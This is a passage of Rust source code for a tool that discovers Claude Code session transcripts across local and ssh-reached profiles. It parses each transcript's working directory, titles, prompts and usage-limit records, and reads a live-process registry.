//! Session discovery: every Claude Code session of every profile on a machine.
//!
//! One row per transcript file. A file that several profiles reach (symlinked
//! project folders, hard links made by an account switch) is listed once, with
//! every profile that reaches it in `reachable_from`.

use crate::os::Text;
use crate::profiles::{self, ProfileDir};
use crate::{os, peer, ssh};
use crate::types::{LiveInfo, SessionInfo, SessionLimit};
use serde_json::{json, Value};
use std::collections::{HashMap, HashSet};
use std::fs;
use std::io::{Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};
use std::sync::{Mutex, OnceLock};
use std::thread;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

const HEAD_BYTES: u64 = 96 * 1024;
const TAIL_BYTES: u64 = 256 * 1024;
const MAX_VALUE_BYTES: usize = 4096;
/// How far past the head the first cwd is looked for before the tail is tried.
const FORWARD_SCAN_BYTES: u64 = 4 * 1024 * 1024;
const CWD_PAT: &[u8] = br#""cwd":""#;
const MAX_CWD_CANDIDATES: usize = 64;

/// Newest transcripts listed per profile on an ssh machine; the rest is
/// reported in the scan notes.
const REMOTE_MAX_PER_PROFILE: usize = 300;
/// Transcripts per detail call: progress survives when a later call times out.
const REMOTE_DETAIL_CHUNK: usize = 40;

#[derive(Debug, Clone, Default, PartialEq)]
struct Parsed {
    cwd: Option<String>,
    git_branch: Option<String>,
    custom_title: Option<String>,
    ai_title: Option<String>,
    summary: Option<String>,
    first_prompt: Option<String>,
    last_prompt: Option<String>,
    /// The last `bridge-session` record: the Remote Control session this
    /// conversation was linked to (`cse_…`).
    bridge: Option<String>,
    /// The last real answer was a usage limit.
    limit: Option<LimitHit>,
    /// The last record came from `claude -p`. Not read over ssh.
    program: bool,
    /// The whole file was searched for a cwd, so "none" is final.
    searched_all: bool,
}

/// A usage limit as Claude Code records it. The record does not name the account.
#[derive(Debug, Clone, PartialEq)]
struct LimitHit {
    label: String,
    account_wide: bool,
    resets_at_ms: Option<u64>,
    hit_at_ms: u64,
}

/// One profile's way to a transcript.
#[derive(Debug, Clone)]
struct Reach {
    profile: usize,
    /// The transcript's path as this profile sees it.
    path: String,
    /// The file really lives in this profile's folder (not behind a symlink).
    owns: bool,
}

struct Item {
    reach: Vec<Reach>,
    session_id: String,
    mtime_ms: u64,
    size: u64,
    parsed: Parsed,
}

struct LiveEntry {
    profile: usize,
    session_id: String,
    cwd: String,
    info: LiveInfo,
    /// From the registry file, ms since epoch.
    updated_ms: Option<u64>,
    /// When the process started, ms since epoch.
    started_ms: Option<u64>,
}

type Cache = Mutex<HashMap<String, (u64, u64, Parsed)>>;

fn cache() -> &'static Cache {
    static C: OnceLock<Cache> = OnceLock::new();
    C.get_or_init(Default::default)
}

// ---------------------------------------------------------------- scan notes

pub const NOTES_SCAN: &str = "scan";
pub const NOTES_LOGINS: &str = "logins";

type Notes = Mutex<HashMap<(String, &'static str), Vec<String>>>;

fn notes() -> &'static Notes {
    static N: OnceLock<Notes> = OnceLock::new();
    N.get_or_init(Default::default)
}

/// Things the last scan of a machine could not show: sessions left out by the
/// cap, details that could not be read, a missing claude binary.
pub fn set_notes(machine: &str, source: &'static str, list: Vec<String>) {
    if let Ok(mut g) = notes().lock() {
        if list.is_empty() {
            g.remove(&(machine.to_string(), source));
        } else {
            g.insert((machine.to_string(), source), list);
        }
    }
}

pub fn scan_notes(machine: &str) -> Vec<String> {
    let g = match notes().lock() {
        Ok(g) => g,
        Err(_) => return Vec::new(),
    };
    [NOTES_SCAN, NOTES_LOGINS]
        .iter()
        .filter_map(|src| g.get(&(machine.to_string(), *src)))
        .flatten()
        .cloned()
        .collect()
}

/// For tests (through `profiles::reset_caches`).
pub(crate) fn reset_cache() {
    if let Ok(mut g) = cache().lock() {
        g.clear();
    }
    if let Ok(mut g) = notes().lock() {
        g.clear();
    }
}

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

/// A Remote Control session id as the registry (`session_…`) or a transcript
/// (`cse_…`) writes it. It goes into a URL, so only a plain token is accepted;
/// no assumption is made about its prefix or length beyond that.
pub(crate) fn valid_bridge_id(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 128
        && !s.starts_with('-')
        && s.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
}

pub(crate) fn is_uuid(s: &str) -> bool {
    s.len() == 36
        && s.bytes().enumerate().all(|(i, b)| {
            if matches!(i, 8 | 13 | 18 | 23) {
                b == b'-'
            } else {
                b.is_ascii_hexdigit()
            }
        })
}

// ---------------------------------------------------------------- byte search

fn find_from(buf: &[u8], pat: &[u8], start: usize) -> Option<usize> {
    if pat.is_empty() || buf.len() < pat.len() {
        return None;
    }
    let last = buf.len() - pat.len();
    let first = pat[0];
    let mut i = start;
    while i <= last {
        match buf[i..=last].iter().position(|&b| b == first) {
            Some(off) => {
                let p = i + off;
                if &buf[p..p + pat.len()] == pat {
                    return Some(p);
                }
                i = p + 1;
            }
            None => return None,
        }
    }
    None
}

fn rfind(buf: &[u8], pat: &[u8]) -> Option<usize> {
    if pat.is_empty() || buf.len() < pat.len() {
        return None;
    }
    let first = pat[0];
    let mut end = buf.len() - pat.len() + 1;
    loop {
        match buf[..end].iter().rposition(|&b| b == first) {
            Some(p) => {
                if &buf[p..p + pat.len()] == pat {
                    return Some(p);
                }
                end = p;
            }
            None => return None,
        }
    }
}

fn hex4(buf: &[u8], i: usize) -> Option<u32> {
    if i + 4 > buf.len() {
        return None;
    }
    let s = std::str::from_utf8(&buf[i..i + 4]).ok()?;
    u32::from_str_radix(s, 16).ok()
}

/// Decodes the JSON string whose first content byte is at `start` (just after the
/// opening quote). Stops at the closing quote. Long values are cut. When the buffer
/// ends before the closing quote: None, or the partial text when `lenient`.
fn decode_json_string(buf: &[u8], start: usize, lenient: bool) -> Option<String> {
    let mut out: Vec<u8> = Vec::new();
    let mut i = start;
    while i < buf.len() {
        if out.len() >= MAX_VALUE_BYTES {
            return Some(String::from_utf8_lossy(&out).into_owned());
        }
        match buf[i] {
            b'"' => return Some(String::from_utf8_lossy(&out).into_owned()),
            b'\\' => {
                i += 1;
                if i >= buf.len() {
                    break;
                }
                match buf[i] {
                    b'n' => out.push(b'\n'),
                    b't' => out.push(b'\t'),
                    b'r' => out.push(b'\r'),
                    b'b' => out.push(8),
                    b'f' => out.push(12),
                    b'u' => {
                        let Some(mut cp) = hex4(buf, i + 1) else { break };
                        i += 4;
                        if (0xD800..0xDC00).contains(&cp)
                            && i + 2 < buf.len()
                            && buf[i + 1] == b'\\'
                            && buf[i + 2] == b'u'
                        {
                            if let Some(lo) = hex4(buf, i + 3) {
                                if (0xDC00..0xE000).contains(&lo) {
                                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                                    i += 6;
                                }
                            }
                        }
                        let ch = char::from_u32(cp).unwrap_or('\u{FFFD}');
                        let mut tmp = [0u8; 4];
                        out.extend_from_slice(ch.encode_utf8(&mut tmp).as_bytes());
                    }
                    c => out.push(c),
                }
            }
            c => out.push(c),
        }
        i += 1;
    }
    if lenient {
        Some(String::from_utf8_lossy(&out).into_owned())
    } else {
        None
    }
}

/// Finds `"key":"` in the buffer (first or last occurrence) and decodes the string.
fn str_value(buf: &[u8], key: &str, last: bool) -> Option<String> {
    let pat = format!("\"{key}\":\"");
    let pat = pat.as_bytes();
    if last {
        let mut end = buf.len();
        loop {
            let p = rfind(&buf[..end], pat)?;
            if let Some(s) = decode_json_string(buf, p + pat.len(), false) {
                return Some(s);
            }
            end = p;
        }
    } else {
        let mut from = 0;
        loop {
            let p = find_from(buf, pat, from)?;
            if let Some(s) = decode_json_string(buf, p + pat.len(), false) {
                return Some(s);
            }
            from = p + 1;
        }
    }
}

fn clean(s: &str, max_chars: usize) -> String {
    let collapsed = s.split_whitespace().collect::<Vec<_>>().join(" ");
    if collapsed.chars().count() > max_chars {
        collapsed.chars().take(max_chars).collect()
    } else {
        collapsed
    }
}

fn non_empty(s: Option<String>, max_chars: usize) -> Option<String> {
    s.map(|v| clean(&v, max_chars)).filter(|v| !v.is_empty())
}

fn first_user_prompt(head: &[u8], complete: bool) -> Option<String> {
    let mut lines: Vec<&[u8]> = head.split(|&b| b == b'\n').collect();
    if !complete {
        lines.pop();
    }
    for line in lines {
        if find_from(line, br#""type":"user""#, 0).is_none() {
            continue;
        }
        let v: Value = match serde_json::from_slice(line) {
            Ok(v) => v,
            Err(_) => continue,
        };
        if v.get("type").and_then(Value::as_str) != Some("user") {
            continue;
        }
        // A compact summary is Claude's text, not the user's first prompt.
        if ["isMeta", "isSidechain", "isCompactSummary"]
            .iter()
            .any(|k| v.get(*k).and_then(Value::as_bool) == Some(true))
        {
            continue;
        }
        let mut texts: Vec<&str> = Vec::new();
        match v.get("message").and_then(|m| m.get("content")) {
            Some(Value::String(s)) => texts.push(s.as_str()),
            Some(Value::Array(items)) => {
                for it in items {
                    if it.get("type").and_then(Value::as_str) == Some("text") {
                        if let Some(t) = it.get("text").and_then(Value::as_str) {
                            texts.push(t);
                        }
                    }
                }
            }
            _ => {}
        }
        for t in texts {
            let t = t.trim();
            if t.is_empty() || t.starts_with('<') || t.starts_with("Caveat") {
                continue;
            }
            return Some(clean(t, 90));
        }
    }
    None
}

fn summary_of(buf: &[u8]) -> Option<String> {
    let p = rfind(buf, br#""type":"summary""#)?;
    let ls = buf[..p]
        .iter()
        .rposition(|&b| b == b'\n')
        .map(|x| x + 1)
        .unwrap_or(0);
    let le = buf[p..]
        .iter()
        .position(|&b| b == b'\n')
        .map(|x| p + x)
        .unwrap_or(buf.len());
    str_value(&buf[ls..le], "summary", false)
}

// ---------------------------------------------------------------- usage limits

/// Ms since the epoch in the form that Claude writes.
#[cfg(any(test, feature = "memory"))]
pub(crate) fn iso(ms: u64) -> String {
    let (days, s) = ((ms / 86_400_000) as i64 + 719_468, ms / 1000 % 86_400);
    let (era, of) = (days / 146_097, days % 146_097);
    let year = (of - of / 1460 + of / 36_524 - of / 146_096) / 365;
    let day = of - (365 * year + year / 4 - year / 100);
    let m = (5 * day + 2) / 153;
    let month = if m < 10 { m + 3 } else { m - 9 };
    format!("{:04}-{month:02}-{:02}T{:02}:{:02}:{:02}.{:03}Z", year + era * 400 + i64::from(month <= 2), day - (153 * m + 2) / 5 + 1, s / 3600, s / 60 % 60, s % 60, ms % 1000)
}

/// Ms since the epoch of "2026-12-12T09:08:07.123Z", the form of a record's timestamp.
pub(crate) fn parse_iso_ms(s: &str) -> Option<u64> {
    let b = s.as_bytes();
    if !s.is_ascii() || b.len() < 20 || b[b.len() - 1] != b'Z' || b[10] != b'T' {
        return None;
    }
    let n = |a: usize, z: usize| s[a..z].parse::<i64>().ok();
    let (y, m, d) = (n(0, 4)?, n(5, 7)?, n(8, 10)?);
    let (hh, mm, ss) = (n(11, 13)?, n(14, 16)?, n(17, 19)?);
    if !(1..=12).contains(&m) || !(1..=31).contains(&d) || hh > 23 || mm > 59 || ss > 60 {
        return None;
    }
    let ms = if b[19] == b'.' { n(20, 23.min(b.len() - 1)).unwrap_or(0) } else { 0 };
    u64::try_from((days_from_civil(y, m, d) * 86_400 + hh * 3600 + mm * 60 + ss) * 1000 + ms).ok()
}

/// "5-hour limit", "weekly limit", or the model's own, as the message calls it.
fn limit_label(text: &str, kind: Option<&str>) -> String {
    let named = ["hit your ", "reached your "].iter().find_map(|p| {
        let rest = &text[text.find(p)? + p.len()..];
        let name = &rest[..rest.find(" limit")?];
        (!name.is_empty() && name.chars().count() <= 30 && !name.contains(['.', '\n'])).then(|| format!("{name} limit"))
    });
    named.unwrap_or_else(|| {
        match kind {
            Some("five_hour") => "5-hour limit",
            Some("seven_day") => "weekly limit",
            _ => "usage limit",
        }
        .to_string()
    })
}

fn limit_of_record(line: &[u8]) -> Option<LimitHit> {
    let v: Value = serde_json::from_slice(line).ok()?;
    let s = |k: &str| v.get(k).and_then(Value::as_str);
    if s("type") != Some("assistant") || s("error") != Some("rate_limit") {
        return None;
    }
    let quota = v.get("quotaLimits");
    let text = v.pointer("/message/content/0/text").and_then(Value::as_str).unwrap_or("");
    let kind = quota.and_then(|q| q.get("rateLimitType")).and_then(Value::as_str);
    Some(LimitHit {
        label: limit_label(text, kind),
        account_wide: matches!(kind, Some("five_hour" | "seven_day")),
        // written in seconds
        resets_at_ms: quota
            .and_then(|q| q.get("resetsAt"))
            .and_then(Value::as_u64)
            .filter(|n| *n > 0)
            .and_then(|n| n.checked_mul(1000)),
        hit_at_ms: s("timestamp").and_then(parse_iso_ms)?,
    })
}

/// The limit the conversation stopped at: the last answer of its main thread is
/// a limit. Placeholders Claude Code writes itself and other API errors are no
/// answers. A quote inside a message is escaped, so these patterns only match
/// real fields. `REMOTE_DETAIL` makes the same choice with awk.
fn limit_of(buf: &[u8]) -> Option<LimitHit> {
    let mut end = buf.len();
    while let Some(p) = rfind(&buf[..end], br#""type":"assistant""#) {
        let ls = buf[..p].iter().rposition(|&b| b == b'\n').map_or(0, |x| x + 1);
        let le = buf[p..].iter().position(|&b| b == b'\n').map_or(buf.len(), |x| p + x);
        let line = &buf[ls..le];
        let has = |pat: &[u8]| find_from(line, pat, 0).is_some();
        if !has(br#""isSidechain":true"#) {
            if has(br#""error":"rate_limit""#) {
                return limit_of_record(line);
            }
            if !has(br#""model":"<synthetic>""#) && !has(br#""isApiErrorMessage":true"#) {
                return None;
            }
        }
        end = ls;
    }
    None
}

/// The last answer of the main thread broke off because Claude's service could not be reached or
/// failed. Limits and sign-ins have names of their own and are not meant.
pub(crate) fn broke_off(buf: &[u8]) -> bool {
    let mut end = buf.len();
    while let Some(p) = rfind(&buf[..end], br#""type":"assistant""#) {
        let ls = buf[..p].iter().rposition(|&b| b == b'\n').map_or(0, |x| x + 1);
        let le = buf[p..].iter().position(|&b| b == b'\n').map_or(buf.len(), |x| p + x);
        let has = |pat: &[u8]| find_from(&buf[ls..le], pat, 0).is_some();
        if !has(br#""isSidechain":true"#) {
            return has(br#""isApiErrorMessage":true"#) && has(br#""error":"server_error""#);
        }
        end = ls;
    }
    false
}

/// The same for a session here, from the end of its transcript.
pub(crate) fn cut_off(session_id: &str) -> bool {
    tail_of(session_id).is_ok_and(|b| broke_off(&b))
}

/// The limit a session here is stopped at: when it met it, and when it ends or ended if that was
/// said. In milliseconds.
pub fn stopped(session_id: &str) -> Option<(u64, Option<u64>)> {
    limit_in(&tail_of(session_id).ok()?)
}

/// The same from the end of a transcript.
pub(crate) fn limit_in(buf: &[u8]) -> Option<(u64, Option<u64>)> {
    let hit = limit_of(buf)?;
    Some((hit.hit_at_ms, hit.resets_at_ms))
}

/// The same from one transcript, and whether it is the limit of the whole account, and not of a model.
#[cfg_attr(windows, allow(dead_code))]
pub(crate) fn stopped_until_at(transcript: &Path) -> Option<(u64, u64, bool)> {
    let hit = limit_of(&tail_at(transcript).ok()?)?;
    Some((hit.hit_at_ms, hit.resets_at_ms?, hit.account_wide))
}

/// The same for a transcript that the list named.
pub(crate) fn cut_off_at(transcript: &Path) -> bool {
    tail_at(transcript).is_ok_and(|b| broke_off(&b))
}

/// What Claude said last, with nothing after it.
#[derive(Debug, PartialEq)]
pub(crate) struct LastAnswer {
    /// The name of its record: another answer has another one.
    pub id: String,
    pub at_ms: u64,
    pub text: String,
}

/// The answer a session here rests on. None while something came after it, as a message of the
/// person or what a tool gave back, and for one that broke off.
pub(crate) fn last_answer(session_id: &str) -> Option<LastAnswer> {
    answer_of(&tail_of(session_id).ok()?)
}

/// One answer is several records with the same message id, one for each part of it.
fn answer_of(buf: &[u8]) -> Option<LastAnswer> {
    let mut found: Option<(String, LastAnswer)> = None;
    for line in buf.rsplit(|&b| b == b'\n').filter(|l| !l.is_empty()) {
        // The first line may begin in the middle; the last one may still be written.
        let Ok(v) = serde_json::from_slice::<Value>(line) else { break };
        if v["isSidechain"] == true || !matches!(v["type"].as_str(), Some("user" | "assistant")) {
            continue;
        }
        let m = &v["message"];
        let id = m["id"].as_str().unwrap_or_default();
        if v["type"] == "user" || found.as_ref().is_some_and(|(of, _)| of != id) {
            break;
        }
        let parts = m["content"].as_array()?;
        if v["isApiErrorMessage"] == true || m["model"] == "<synthetic>" || parts.iter().any(|p| p["type"] == "tool_use") {
            return None;
        }
        let text = parts.iter().filter(|p| p["type"] == "text").filter_map(|p| p["text"].as_str()).collect::<Vec<_>>().join("\n\n");
        match &mut found {
            Some((_, a)) if text.is_empty() || a.text.is_empty() => a.text.insert_str(0, &text),
            Some((_, a)) => a.text = format!("{text}\n\n{}", a.text),
            None => found = Some((id.into(), LastAnswer { id: v["uuid"].as_str()?.into(), at_ms: v["timestamp"].as_str().and_then(parse_iso_ms)?, text })),
        }
    }
    found.map(|(_, a)| a).filter(|a| !a.text.trim().is_empty())
}

/// The one that was written last, where several accounts have it.
pub(crate) fn transcript(session_id: &str) -> Option<std::path::PathBuf> {
    transcripts(session_id).into_iter().max_by_key(|p| fs::metadata(p).and_then(|m| m.modified()).ok())
}

pub(crate) fn tail_of(session_id: &str) -> std::io::Result<Vec<u8>> {
    let newest = transcript(session_id);
    tail_at(&newest.ok_or(std::io::ErrorKind::NotFound)?)
}

fn tail_at(transcript: &Path) -> std::io::Result<Vec<u8>> {
    tail_from(transcript, 262_144)
}

pub(crate) fn tail_from(transcript: &Path, most: u64) -> std::io::Result<Vec<u8>> {
    let mut f = fs::File::open(transcript)?;
    let len = f.metadata()?.len();
    f.seek(SeekFrom::Start(len.saturating_sub(most)))?;
    let mut b = Vec::new();
    f.read_to_end(&mut b)?;
    Ok(b)
}

/// The account a limit belongs to, when that is certain: the only one that
/// reaches the transcript, or the one whose process was already running it.
fn limit_account(hit: &LimitHit, reachable: &[String], live: Option<(&LiveEntry, &str)>) -> Option<String> {
    if let [only] = reachable {
        return Some(only.clone());
    }
    let (l, dir) = live?;
    l.started_ms.filter(|t| *t <= hit.hit_at_ms).map(|_| dir.to_string())
}

// ---------------------------------------------------------------- cwd choice

/// Claude Code's project folder name for a working directory: every UTF-16
/// code unit outside [A-Za-z0-9] becomes '-'.
pub(crate) fn encode_cwd(cwd: &str) -> String {
    cwd.encode_utf16()
        .map(|u| match u8::try_from(u) {
            Ok(b) if b.is_ascii_alphanumeric() => b as char,
            _ => '-',
        })
        .collect()
}

/// Appends the distinct cwd values of a buffer, in order of first appearance.
fn cwd_values(buf: &[u8], out: &mut Vec<String>) {
    let limit = out.len() + MAX_CWD_CANDIDATES;
    let mut from = 0;
    while out.len() < limit {
        let Some(p) = find_from(buf, CWD_PAT, from) else { break };
        from = p + CWD_PAT.len();
        if let Some(v) = decode_json_string(buf, from, false) {
            let v = os::slashes(&v);
            if !v.is_empty() && !out.contains(&v) {
                out.push(v);
            }
        }
    }
}

/// A record's cwd is the shell's folder at that moment, and a transcript's head
/// is not always the start of the session. The session's own folder is the one
/// its project folder is named after, or lies above a value; else the first found.
/// (After `/cd` the head still names the old folder, and the tail may only hold
/// folders inside the new one.)
fn pick_cwd(cands: &[String], folder: &str) -> Option<String> {
    let above = || {
        cands.iter().find_map(|c| {
            Path::new(c)
                .ancestors()
                .filter_map(Path::to_str)
                .find(|a| encode_cwd(a) == folder)
                .map(str::to_string)
        })
    };
    above().or_else(|| crate::moving::came_to(folder)).or_else(|| cands.first().cloned())
}

fn folder_of(path: &str) -> &str {
    path.rsplit('/').nth(1).unwrap_or("")
}

/// `tail` is None when the head holds the whole file. `forward` is the first
/// cwd found by reading on past the head, when the head has none. `folder` is
/// the name of the project folder the transcript lies in.
fn parse_buffers(head: &[u8], forward: Option<String>, tail: Option<&[u8]>, folder: &str) -> Parsed {
    let complete = tail.is_none();
    let last_of = |key: &str| -> Option<String> {
        match tail {
            Some(t) => str_value(t, key, true).or_else(|| str_value(head, key, true)),
            None => str_value(head, key, true),
        }
    };
    let summary = match tail {
        Some(t) => summary_of(t).or_else(|| summary_of(head)),
        None => summary_of(head),
    };
    let mut cands: Vec<String> = Vec::new();
    cwd_values(head, &mut cands);
    if cands.is_empty() {
        cands.extend(forward);
    }
    if !cands.iter().any(|c| encode_cwd(c) == folder) {
        if let Some(t) = tail {
            cwd_values(t, &mut cands);
        }
    }
    Parsed {
        cwd: pick_cwd(&cands, folder),
        git_branch: last_of("gitBranch").filter(|s| !s.trim().is_empty()),
        custom_title: non_empty(last_of("customTitle"), 200),
        ai_title: non_empty(last_of("aiTitle"), 200),
        summary: non_empty(summary, 200),
        first_prompt: first_user_prompt(head, complete),
        last_prompt: non_empty(last_of("lastPrompt"), 200),
        bridge: last_of("bridgeSessionId").filter(|b| valid_bridge_id(b)),
        limit: limit_of(tail.unwrap_or(head)),
        program: last_of("entrypoint").as_deref() == Some("sdk-cli"),
        searched_all: complete,
    }
}

/// The first cwd after the head. A first record can be far larger than the head
/// (a pasted file, an image), and it is written before the record's cwd.
fn forward_cwd(f: &mut fs::File, size: u64) -> Option<String> {
    // Starts a little before the head's end: a value cut by it is found whole here.
    let start = HEAD_BYTES.saturating_sub(2 * MAX_VALUE_BYTES as u64);
    let end = size.min(HEAD_BYTES + FORWARD_SCAN_BYTES);
    f.seek(SeekFrom::Start(start)).ok()?;
    let mut chunk = vec![0u8; 256 * 1024];
    let mut buf: Vec<u8> = Vec::new();
    let mut pos = start;
    while pos < end {
        let want = ((end - pos) as usize).min(chunk.len());
        let n = f.read(&mut chunk[..want]).ok()?;
        if n == 0 {
            break;
        }
        pos += n as u64;
        buf.extend_from_slice(&chunk[..n]);
        // What to carry into the next read: a possible split pattern, or a
        // value that runs past the end of the buffer.
        let mut keep_from = buf.len().saturating_sub(CWD_PAT.len() - 1);
        let mut from = 0;
        while let Some(p) = find_from(&buf, CWD_PAT, from) {
            from = p + CWD_PAT.len();
            match decode_json_string(&buf, from, false) {
                Some(v) if !v.is_empty() => return Some(crate::os::slashes(&v)),
                Some(_) => {}
                None => {
                    keep_from = p;
                    break;
                }
            }
        }
        buf.drain(..keep_from);
    }
    None
}

fn parse_file(path: &str, size: u64, folder: &str) -> Option<Parsed> {
    let mut f = fs::File::open(path).ok()?;
    if size <= HEAD_BYTES + TAIL_BYTES {
        let mut buf = Vec::with_capacity(size as usize + 1);
        (&mut f)
            .take(HEAD_BYTES + TAIL_BYTES + 65536)
            .read_to_end(&mut buf)
            .ok()?;
        Some(parse_buffers(&buf, None, None, folder))
    } else {
        let mut head = Vec::with_capacity(HEAD_BYTES as usize);
        (&mut f).take(HEAD_BYTES).read_to_end(&mut head).ok()?;
        let mut in_head = Vec::new();
        cwd_values(&head, &mut in_head);
        let forward = if in_head.is_empty() {
            forward_cwd(&mut f, size)
        } else {
            None
        };
        f.seek(SeekFrom::Start(size - TAIL_BYTES)).ok()?;
        let mut tail = Vec::with_capacity(TAIL_BYTES as usize);
        (&mut f).take(TAIL_BYTES).read_to_end(&mut tail).ok()?;
        Some(parse_buffers(&head, forward, Some(&tail), folder))
    }
}

// ---------------------------------------------------------------- local scan

struct Found {
    reach: Vec<Reach>,
    canonical: String,
    session_id: String,
    mtime_ms: u64,
    size: u64,
}

/// One transcript in a project folder.
struct DirFile {
    name: String,
    stem: String,
    canonical: String,
    dev: u64,
    ino: u64,
    mtime_ms: u64,
    size: u64,
}

fn canon_str(p: &str) -> String {
    os::canonical(p)
        .map(|p| p.text())
        .unwrap_or_else(|_| p.to_string())
}

fn list_project_dir(pdir: &Path, canon_pdir: &Path) -> Vec<DirFile> {
    let mut out = Vec::new();
    let Ok(rd) = fs::read_dir(pdir) else { return out };
    for f in rd.flatten() {
        let name = f.file_name().text();
        let Some(stem) = name.strip_suffix(".jsonl") else { continue };
        if !is_uuid(stem) {
            continue;
        }
        let p = f.path();
        let Ok(meta) = fs::metadata(&p) else { continue };
        if !meta.is_file() {
            continue;
        }
        // Only a symlinked file needs its own realpath; the folder's is known.
        let canonical = if f.file_type().map(|t| t.is_symlink()).unwrap_or(true) {
            match os::canonical(&p) {
                Ok(c) => c,
                Err(_) => continue,
            }
        } else {
            canon_pdir.join(&name)
        };
        let (dev, ino) = os::file_id(&p, &meta);
        out.push(DirFile {
            stem: stem.to_string(),
            name,
            canonical: canonical.text(),
            dev,
            ino,
            mtime_ms: meta
                .modified()
                .ok()
                .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
                .map(|d| d.as_millis() as u64)
                .unwrap_or(0),
            size: meta.len(),
        });
    }
    out
}

fn local_items(dirs: &[ProfileDir]) -> Vec<Item> {
    let canon_dirs: Vec<String> = dirs.iter().map(|d| canon_str(&d.dir)).collect();
    // A project folder shared by several profiles is read once.
    let mut listings: HashMap<String, Vec<DirFile>> = HashMap::new();
    let mut found: Vec<Found> = Vec::new();
    let mut index: HashMap<(u64, u64, String), usize> = HashMap::new();

    for (pi, d) in dirs.iter().enumerate() {
        let projects = Path::new(&d.dir).join("projects");
        let Ok(rd) = fs::read_dir(&projects) else { continue };
        let own_prefix = format!("{}/", canon_dirs[pi]);
        for ent in rd.flatten() {
            let pdir = ent.path();
            let Ok(canon_pdir) = os::canonical(&pdir) else { continue };
            if !canon_pdir.is_dir() {
                continue;
            }
            let files = listings
                .entry(canon_pdir.text())
                .or_insert_with(|| list_project_dir(&pdir, &canon_pdir));
            for f in files.iter() {
                let reach = Reach {
                    profile: pi,
                    path: pdir.join(&f.name).text(),
                    owns: f.canonical.starts_with(&own_prefix),
                };
                // Same device and inode: the same file, whether it is reached
                // through a symlink or through a hard link.
                match index.get(&(f.dev, f.ino, f.stem.clone())) {
                    Some(&i) => {
                        if !found[i].reach.iter().any(|r| r.profile == pi) {
                            found[i].reach.push(reach);
                        }
                    }
                    None => {
                        index.insert((f.dev, f.ino, f.stem.clone()), found.len());
                        found.push(Found {
                            reach: vec![reach],
                            canonical: f.canonical.clone(),
                            session_id: f.stem.clone(),
                            mtime_ms: f.mtime_ms,
                            size: f.size,
                        });
                    }
                }
            }
        }
    }

    // Which transcripts changed since the last scan?
    let key = |c: &str| format!("local\u{0}{c}");
    let mut parsed: HashMap<String, Parsed> = HashMap::new();
    let mut todo: Vec<(String, u64, u64)> = Vec::new();
    {
        let mut g = cache().lock().ok();
        for f in &found {
            match g.as_ref().and_then(|g| g.get(&key(&f.canonical))) {
                Some((m, s, p)) if *m == f.mtime_ms && *s == f.size => {
                    parsed.insert(f.canonical.clone(), p.clone());
                }
                _ => todo.push((f.canonical.clone(), f.mtime_ms, f.size)),
            }
        }
        // Entries of transcripts that are gone would otherwise stay for the
        // life of the process.
        if let Some(g) = g.as_mut() {
            let seen: HashSet<String> = found.iter().map(|f| key(&f.canonical)).collect();
            g.retain(|k, _| !k.starts_with("local\u{0}") || seen.contains(k));
        }
    }

    if !todo.is_empty() {
        let workers = 8usize.min(todo.len());
        let chunk = todo.len().div_ceil(workers);
        let results: Vec<(String, u64, u64, Option<Parsed>)> = thread::scope(|s| {
            let handles: Vec<_> = todo
                .chunks(chunk)
                .map(|part| {
                    s.spawn(move || {
                        part.iter()
                            .map(|(c, m, sz)| (c.clone(), *m, *sz, parse_file(c, *sz, folder_of(c))))
                            .collect::<Vec<_>>()
                    })
                })
                .collect();
            handles
                .into_iter()
                .flat_map(|h| h.join().unwrap_or_default())
                .collect()
        });
        let mut g = cache().lock().ok();
        for (c, m, sz, p) in results {
            if let Some(p) = p {
                if let Some(g) = g.as_mut() {
                    g.insert(key(&c), (m, sz, p.clone()));
                }
                parsed.insert(c, p);
            }
        }
    }

    found
        .into_iter()
        .filter_map(|f| {
            let p = parsed.get(&f.canonical)?.clone();
            Some(Item {
                reach: f.reach,
                session_id: f.session_id,
                mtime_ms: f.mtime_ms,
                size: f.size,
                parsed: p,
            })
        })
        .collect()
}

// ---------------------------------------------------------------- live registry

struct LiveRec {
    pid: u32,
    session_id: String,
    cwd: String,
    info: LiveInfo,
    /// The process start time claude recorded, as `ps -o lstart=` prints it in UTC.
    proc_start: Option<String>,
    updated_ms: Option<u64>,
    started_ms: Option<u64>,
    whole: bool,
}

/// The first whole value in a file of Claude's. One such file ended in a second brace and was not written
/// again for hours. What stands before that can be shown, but the conversation may have changed since.
/// The second: nothing but the value stands there.
pub(crate) fn first_json(text: &str) -> Option<(Value, bool)> {
    let mut all = serde_json::Deserializer::from_str(text).into_iter();
    let first = all.next()?.ok()?;
    Some((first, text[all.byte_offset()..].trim().is_empty()))
}

fn live_from_json(text: &str, fallback_pid: Option<u32>) -> Option<LiveRec> {
    let (v, whole) = first_json(text)?;
    let pid = v
        .get("pid")
        .and_then(Value::as_u64)
        .map(|p| p as u32)
        .or(fallback_pid)?;
    let session_id = v.get("sessionId").and_then(Value::as_str)?.to_string();
    // The id goes into command lines; a registry file on another machine is not trusted text.
    if !is_uuid(&session_id) {
        return None;
    }
    let s = |k: &str| {
        v.get(k)
            .and_then(Value::as_str)
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
    };
    let ms = |k: &str| v.get(k).and_then(Value::as_u64).filter(|n| *n > 0);
    let info = LiveInfo {
        pid,
        status: s("status").unwrap_or_else(|| "idle".to_string()),
        kind: s("kind").unwrap_or_else(|| "interactive".to_string()),
        name: s("name"),
        // Bound for `claude attach <jobId>`: a short id, never an option or several words.
        job_id: s("jobId").filter(|j| {
            j.len() <= 32
                && !j.starts_with('-')
                && j.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
        }),
        bridge_session_id: s("bridgeSessionId").filter(|b| valid_bridge_id(b)),
        status_at: ms("statusUpdatedAt"),
    };
    Some(LiveRec {
        whole,
        pid,
        session_id,
        cwd: os::slashes(&s("cwd").unwrap_or_default()),
        info,
        started_ms: s("procStart")
            .and_then(|t| parse_lstart(&t))
            .and_then(|t| u64::try_from(t * 1000).ok())
            .or_else(|| ms("startedAt")),
        proc_start: s("procStart"),
        updated_ms: ms("updatedAt")
